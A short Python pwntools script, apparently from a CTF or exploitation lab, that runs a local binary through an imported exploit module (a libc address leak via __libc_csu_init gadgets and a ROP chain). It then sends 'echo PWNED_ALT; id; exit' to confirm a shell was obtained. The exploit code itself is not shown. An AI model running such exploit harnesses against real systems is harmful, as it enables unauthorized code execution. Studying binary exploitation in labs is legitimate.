#!/usr/bin/env python3
"""非交互式验证对照方案 exp7_alt.py（csu 泄露 + 重叠 pop rdi）。

用法: python3 verify_alt.py
"""

import sys
import time

from pwn import *

import exp7_alt


def main():
    p = process(exp7_alt.BINARY)
    base = exp7_alt.exploit(p)
    time.sleep(0.4)
    p.sendline(b'echo PWNED_ALT; id; exit')
    out = p.recvrepeat(2)
    sys.stdout.write(out.decode('utf-8', 'replace'))
    ok = b'PWNED_ALT' in out and b'uid=' in out
    print(f'\n[verify-alt] libc_base = {base:#x}, result = {"OK" if ok else "FAILED"}')
    return 0 if ok else 1


if __name__ == '__main__':
    sys.exit(main())
